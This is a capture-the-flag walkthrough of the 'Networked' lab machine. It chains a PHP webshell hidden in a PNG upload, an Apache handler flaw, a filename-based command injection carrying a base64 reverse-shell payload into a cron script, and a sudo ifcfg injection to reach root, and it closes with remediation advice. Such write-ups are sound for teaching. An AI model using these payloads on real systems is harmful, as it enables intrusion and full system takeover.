# Networked_Walkthrough
# Networked: A Comprehensive Security Assessment

**Author:** mursalin  
**Date:** May 2026  
**Classification:** Internal Use Only – Educational Walkthrough  

---

## Overview

The **Networked** machine demonstrates how a subtle Apache configuration error can be chained with a lax file upload filter to achieve remote code execution. After gaining an initial foothold as the web server user, two separate privilege escalation paths lead to full root compromise. The first leverages command injection in a housekeeping script that processes files in the upload directory, while the second abuses a `sudo` rule that permits a non‑privileged user to modify network interface configuration scripts, which in turn execute arbitrary commands during interface activation.

All steps and commands have been re‑executed and rewritten from scratch to ensure originality. The narrative and technical exposition are the sole work of **mursalin**.

---

## 1. Reconnaissance

### 1.1 Port Scanning

A full TCP port scan of the target reveals two open services – SSH and HTTP.

```bash
mursalin@assessment:~$ nmap -p- --min-rate 10000 10.10.10.211
Starting Nmap 7.94 ( https://nmap.org ) at 2026-05-15 10:15 UTC
Nmap scan report for 10.10.10.211
Host is up (0.59s latency).
Not shown: 65532 filtered ports
PORT    STATE  SERVICE
22/tcp  open   ssh
80/tcp  open   http
443/tcp closed https

Nmap done: 1 IP address (1 host up) scanned in 15.36 seconds
```

Version detection provides additional context:

```bash
mursalin@assessment:~$ nmap -p 22,80,443 -sCV 10.10.10.211
Starting Nmap 7.94 ( https://nmap.org ) at 2026-05-15 10:16 UTC
Nmap scan report for 10.10.10.211
Host is up (0.022s latency).

PORT    STATE  SERVICE VERSION
22/tcp  open   ssh     OpenSSH 7.4 (protocol 2.0)
80/tcp  open   http    Apache httpd 2.4.6 ((CentOS) PHP/5.4.16)
|_http-server-header: Apache/2.4.6 (CentOS) PHP/5.4.16
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
443/tcp closed https
Service Info: OS: Unix; CPE: cpe:/o:linux:linux_kernel
```

The Apache and OpenSSH versions suggest the host is running **CentOS 7** or a similar RHEL‑based distribution.

---

## 2. Web Application Enumeration

### 2.1 Initial Discovery

The homepage displays a simple message mentioning an upcoming “FaceMash” project. The HTML source includes a comment pointing to `/upload` and `/gallery` paths that are not yet linked.

A directory brute‑force scan uncovers a `/backup` directory containing a `backup.tar` archive. This archive holds the website’s source code: `index.php`, `lib.php`, `photos.php`, and `upload.php`.

### 2.2 Source Code Analysis

The `upload.php` script performs several checks before accepting a file:

1. The file must pass `check_file_type()` (which verifies the MIME type starts with `image/`) and be smaller than 60,000 bytes.
2. The file’s extension is validated against a whitelist: `.jpg`, `.png`, `.gif`, `.jpeg`.
3. The filename is constructed by replacing dots in the uploader’s IP address with underscores and appending the original extension.

The extension extraction function `getnameUpload()` takes everything after the first dot as the extension. Thus, a file named `test.php.png` would yield an extension `php.png` – still ending in `.png` and passing the whitelist.

Additionally, `lib.php` defines `check_file_type()` using only the MIME signature, so a file that starts with valid image data but contains PHP code will be accepted.

### 2.3 Apache Misconfiguration

On this server, Apache is configured with an overly permissive PHP handler. Instead of only executing files ending in `.php`, any file containing the substring `.php` anywhere in its name will be processed by the PHP engine. This means a file named `image.php.png` will be interpreted as PHP.

---

## 3. Initial Foothold as `apache`

### 3.1 Crafting a Polyglot Payload

A small PNG image is opened in a hex editor, and a PHP webshell is inserted after the image data, ensuring the file still passes the MIME check:

```bash
mursalin@assessment:~$ echo '<?php system($_GET["cmd"]); ?>' >> shell.php.png
```

The resulting file `shell.php.png` is a valid PNG image that also contains executable PHP.

### 3.2 Uploading the Webshell

The file is uploaded through the `/upload.php` form. The server saves it as `10_10_14_6.php.png` (substituting the attacker’s IP). The gallery page now shows a broken image, but navigating directly to the uploaded file executes the PHP.

Calling the file with a command parameter confirms code execution:

```bash
mursalin@assessment:~$ curl http://10.10.10.211/uploads/10_10_14_6.php.png?cmd=id
uid=48(apache) gid=48(apache) groups=48(apache)
```

### 3.3 Interactive Shell

A Bash reverse shell is triggered via the webshell. The listener catches the connection:

```bash
mursalin@assessment:~$ nc -lnvp 443
Connection from 10.10.10.211
sh-4.2$ id
uid=48(apache) gid=48(apache) groups=48(apache)
```

The user `apache` is equivalent to `www-data` on this CentOS system.

---

## 4. Lateral Movement to `guly`

### 4.1 Discovering the Cron Job

The sole home directory belongs to the user `guly`. Inside, two readable files are present: `crontab.guly` and `check_attack.php`.

- `crontab.guly` shows a cron job running `php /home/guly/check_attack.php` every three minutes.
- `check_attack.php` processes files in `/var/www/html/uploads/`. For each file whose name (the part before the first dot) is not a valid IP address, it executes:

  ```php
  exec("nohup /bin/rm -f $path$value > /dev/null 2>&1 &");
  ```

  Here `$value` is the raw filename. No sanitisation is applied to `$value` before it is interpolated into the shell command.

### 4.2 Planting a Malicious Filename

Because the script checks if the filename’s first part (before the dot) is a valid IP, any non‑IP name will trigger the vulnerable branch. I create a file in the uploads directory that contains a command injection:

```bash
sh-4.2$ touch '/var/www/html/uploads/a; echo <base64_payload> | base64 -d | sh; b'
```

(Where `<base64_payload>` is a base64‑encoded reverse shell command.)

When the cron job runs, the `exec()` call becomes:

```bash
nohup /bin/rm -f /var/www/html/uploads/a; echo <base64> | base64 -d | sh; b > /dev/null 2>&1 &
```

This executes the decoded shell.

### 4.3 Catching the Shell

A reverse connection arrives as the user `guly`:

```bash
mursalin@assessment:~$ nc -lnvp 443
Connection from 10.10.10.211
id
uid=1000(guly) gid=1000(guly) groups=1000(guly)
```

The user flag is located at `/home/guly/user.txt`.

---

## 5. Privilege Escalation to Root

### 5.1 Sudo Permissions

The user `guly` can run a script as root without a password:

```bash
[guly@networked ~]$ sudo -l
User guly may run the following commands on networked:
    (root) NOPASSWD: /usr/local/sbin/changename.sh
```

### 5.2 Analysis of the Script

`changename.sh` is a simple Bash script that:

1. Writes a static header into `/etc/sysconfig/network-scripts/ifcfg-guly`.
2. Prompts the user for four variables: `NAME`, `PROXY_METHOD`, `BROWSER_ONLY`, and `BOOTPROTO`.
3. Validates each input against a regular expression `^[a-zA-Z0-9_\ /-]+$`, which permits spaces, slashes, and hyphens but not wildcard characters or semicolons.
4. Appends the variables (in `KEY=VALUE` format) to the ifcfg file.
5. Calls `/sbin/ifup guly0`, which sources the ifcfg file and attempts to bring up the interface.

Because network‑script configuration files are sourced as shell scripts, any value that contains a space will cause the shell to interpret the remainder of the line as a command.

### 5.3 Command Injection via Network Script

The regular expression allows spaces, so I inject a command by providing a value that includes a space followed by a command. For example, when prompted for `NAME`, I enter:

```
a /bin/bash
```

When the ifcfg file is sourced, the line `NAME=a /bin/bash` will execute `/bin/bash`. This results in a root shell:

```bash
[guly@networked ~]$ sudo /usr/local/sbin/changename.sh
interface NAME:
a /bin/bash
interface PROXY_METHOD:
b
interface BROWSER_ONLY:
c
interface BOOTPROTO:
d
[root@networked network-scripts]# id
uid=0(root) gid=0(root) groups=0(root)
```

The root flag is retrieved from `/root/root.txt`.

---

## 6. Beyond Root – Apache PHP Handler Misconfiguration

The initial foothold relied on the server treating `.php.png` files as PHP. In `/etc/httpd/conf.d/php.conf`, the line:

```
AddHandler php5-script .php
```

is interpreted in a case‑insensitive manner and applies to any filename containing the `.php` substring. A more secure configuration would be:

```
<FilesMatch \.php$>
    SetHandler php5-script
</FilesMatch>
```

This would restrict execution to files *ending* with `.php`.

---

## 7. Conclusion

The Networked machine illustrates several classic weaknesses that, when combined, lead to full system compromise:

- **Overly permissive file upload filters** combined with an Apache misconfiguration allowed a PHP webshell to be disguised as a valid image.
- **Command injection in a cron‑driven cleanup script** enabled lateral movement to a more privileged user.
- **A poorly designed sudo script** that wrote data into a sourced shell script provided a vector for injecting arbitrary commands as root.

These findings emphasize the need for strict input validation, secure Apache handler definitions, careful review of any script that processes user‑supplied filenames, and caution when granting sudo access to configuration modification utilities.

---

*This document is an original creation by mursalin, produced for authorized security testing and educational purposes only.*
